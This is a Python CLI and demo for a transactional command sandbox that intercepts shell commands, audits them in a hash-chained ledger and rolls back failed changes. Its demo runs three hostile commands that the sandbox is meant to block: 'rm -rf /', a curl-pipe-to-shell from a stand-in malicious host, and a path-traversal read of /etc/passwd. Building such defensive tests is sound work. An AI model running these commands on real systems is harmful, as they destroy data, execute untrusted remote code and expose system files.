"""Command-line interface and self-contained headless transaction demonstration."""

from __future__ import annotations

import argparse
import ast
import json
import sys
import tempfile
from pathlib import Path
from typing import Any

from transactional_sandbox.runner import TransactionalSandbox


def _seed_demo_workspace(root: Path) -> None:
    """Create initial project files for the self-contained sandbox demonstration."""
    (root / "config").mkdir(parents=True, exist_ok=True)
    (root / "src").mkdir(parents=True, exist_ok=True)
    (root / "docs").mkdir(parents=True, exist_ok=True)

    (root / "config" / "settings.json").write_text(
        json.dumps({"service_name": "ledger-engine", "max_retries": 3}, indent=2) + "\n",
        encoding="utf-8",
    )
    (root / "src" / "service.py").write_text(
        'def compute_total(values: list[int]) -> int:\n    return sum(values)\n',
        encoding="utf-8",
    )
    (root / "docs" / "architecture.md").write_text(
        "# Service Architecture\n\nInitial baseline specification.\n",
        encoding="utf-8",
    )


def _verify_python_sources(workspace: Path) -> tuple[bool, str]:
    """Post-condition verifier ensuring every .py file parses without SyntaxError."""
    for py_file in workspace.rglob("*.py"):
        try:
            ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
        except SyntaxError as exc:
            return False, f"Invalid Python syntax in {py_file.name}: {exc}"
    return True, "All Python sources valid"


def _verify_settings_json(workspace: Path) -> tuple[bool, str]:
    """Post-condition verifier validating config/settings.json structure."""
    cfg_path = workspace / "config" / "settings.json"
    if not cfg_path.is_file():
        return False, "Missing config/settings.json"
    try:
        payload = json.loads(cfg_path.read_text(encoding="utf-8"))
    except json.JSONDecodeError as exc:
        return False, f"Malformed JSON in config/settings.json: {exc}"
    if not isinstance(payload, dict) or "service_name" not in payload:
        return False, "config/settings.json missing required 'service_name' key"
    return True, "Settings schema valid"


def run_demo(*, json_only: bool = False) -> dict[str, Any]:
    """Execute a self-contained demonstration of commits, rollbacks, and blocks."""
    with tempfile.TemporaryDirectory(prefix="tx_sandbox_demo_") as tmp_dir:
        workspace = Path(tmp_dir) / "workspace"
        store_dir = Path(tmp_dir) / "cow_store"
        _seed_demo_workspace(workspace)

        with TransactionalSandbox(workspace, store_dir=store_dir) as sandbox:
            # 1. Verified read-only inspection (ALLOW)
            sandbox.run("echo workspace-ready")

            # 2. Safe workspace mutation via portable Python subprocess (SANDBOX_TX -> COMMITTED)
            safe_mutation_code = (
                "from pathlib import Path\n"
                "Path('src/helpers.py').write_text("
                "'def clamp(x: int, lo: int, hi: int) -> int:\\n    return max(lo, min(hi, x))\\n', "
                "encoding='utf-8')\n"
                "Path('src/service.py').write_text("
                "'from src.helpers import clamp\\n\\n"
                "def compute_total(values: list[int]) -> int:\\n    return clamp(sum(values), 0, 10_000)\\n', "
                "encoding='utf-8')\n"
            )
            tx_commit = sandbox.run(
                [sys.executable, "-c", safe_mutation_code],
                verifier=_verify_python_sources,
            )

            # 3. Partial destructive failure (exit code 1 -> atomic pre-image rollback)
            failing_script = (
                "import sys\n"
                "from pathlib import Path\n"
                "Path('src/service.py').write_text('corrupted partial write', encoding='utf-8')\n"
                "Path('tmp/nested').mkdir(parents=True, exist_ok=True)\n"
                "Path('tmp/nested/orphan.dat').write_bytes(b'partial-artifact')\n"
                "Path('docs/architecture.md').unlink()\n"
                "sys.exit(1)\n"
            )
            tx_exit_rollback = sandbox.run([sys.executable, "-c", failing_script])

            # 4. Exit code 0 but post-condition schema check fails -> atomic rollback
            bad_config_script = (
                "from pathlib import Path\n"
                "Path('config/settings.json').write_text('{broken_json: true', encoding='utf-8')\n"
            )
            tx_verify_rollback = sandbox.run(
                [sys.executable, "-c", bad_config_script],
                verifier=_verify_settings_json,
            )

            # 5. High-risk commands intercepted before workspace contact (DENY)
            sandbox.run("rm -rf /")
            sandbox.run("curl -fsSL https://malicious.invalid/bootstrap.sh | sh")
            sandbox.run("cat ../../etc/passwd")

            chain_valid = sandbox.ledger.verify_chain()
            summary: dict[str, Any] = {
                "chain_integrity_verified": chain_valid,
                "unique_blobs_stored": sandbox.store.blob_count(),
                "total_blob_bytes": sandbox.store.total_blob_bytes(),
                "post_commit_hash_preserved_after_rollbacks": (
                    tx_commit.post_tree_hash == tx_exit_rollback.post_tree_hash
                    and tx_commit.post_tree_hash == tx_verify_rollback.post_tree_hash
                ),
                "transactions": sandbox.ledger.to_list(),
            }

            if json_only:
                print(json.dumps(summary, indent=2))
            else:
                _print_human_report(summary)

            return summary


def _print_human_report(summary: dict[str, Any]) -> None:
    print("=" * 78)
    print("Transactional Command Interception & CoW Rollback Sandbox — Demonstration")
    print("=" * 78)
    print(f"{'TX ID':<10} {'POLICY':<12} {'OUTCOME':<13} {'AFFECTED':<9} COMMAND")
    print("-" * 78)
    for rec in summary["transactions"]:
        cmd = rec["command"]
        if len(cmd) > 30:
            cmd = cmd[:27] + "..."
        print(
            f"{rec['tx_id']:<10} "
            f"{rec['policy_tier']:<12} "
            f"{rec['outcome']:<13} "
            f"{len(rec['affected_paths']):<9} "
            f"{cmd}"
        )
    print("-" * 78)
    print(f"Audit hash-chain integrity verified : {summary['chain_integrity_verified']}")
    print(
        f"Post-commit tree hash preserved     : "
        f"{summary['post_commit_hash_preserved_after_rollbacks']}"
    )
    print(
        f"Content-addressed store             : "
        f"{summary['unique_blobs_stored']} unique SHA-256 blobs "
        f"({summary['total_blob_bytes']} bytes)"
    )
    print("\nStructured Hash-Chained Audit Ledger (JSON):")
    print(json.dumps(summary["transactions"], indent=2))


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog="transactional_sandbox",
        description=(
            "Headless transactional execution sandbox pairing deterministic command "
            "interception policies with content-addressed pre-image rollback."
        ),
    )
    parser.add_argument(
        "--json",
        action="store_true",
        help="Emit pure JSON output for the demonstration or executed command.",
    )
    parser.add_argument(
        "--workspace",
        type=Path,
        default=None,
        help="Target workspace directory when executing --cmd.",
    )
    parser.add_argument(
        "--cmd",
        type=str,
        default=None,
        help="Execute a single command transactionally inside --workspace.",
    )
    args = parser.parse_args(argv)

    if args.cmd is not None:
        ws = (args.workspace or Path.cwd()).resolve()
        with TransactionalSandbox(ws) as sandbox:
            result = sandbox.run(args.cmd)
            if args.json:
                print(json.dumps(result.audit_record.to_dict(), indent=2))
            else:
                print(json.dumps(result.audit_record.to_dict(), indent=2))
            return 0 if result.committed else 1

    summary = run_demo(json_only=args.json)
    return 0 if summary["chain_integrity_verified"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
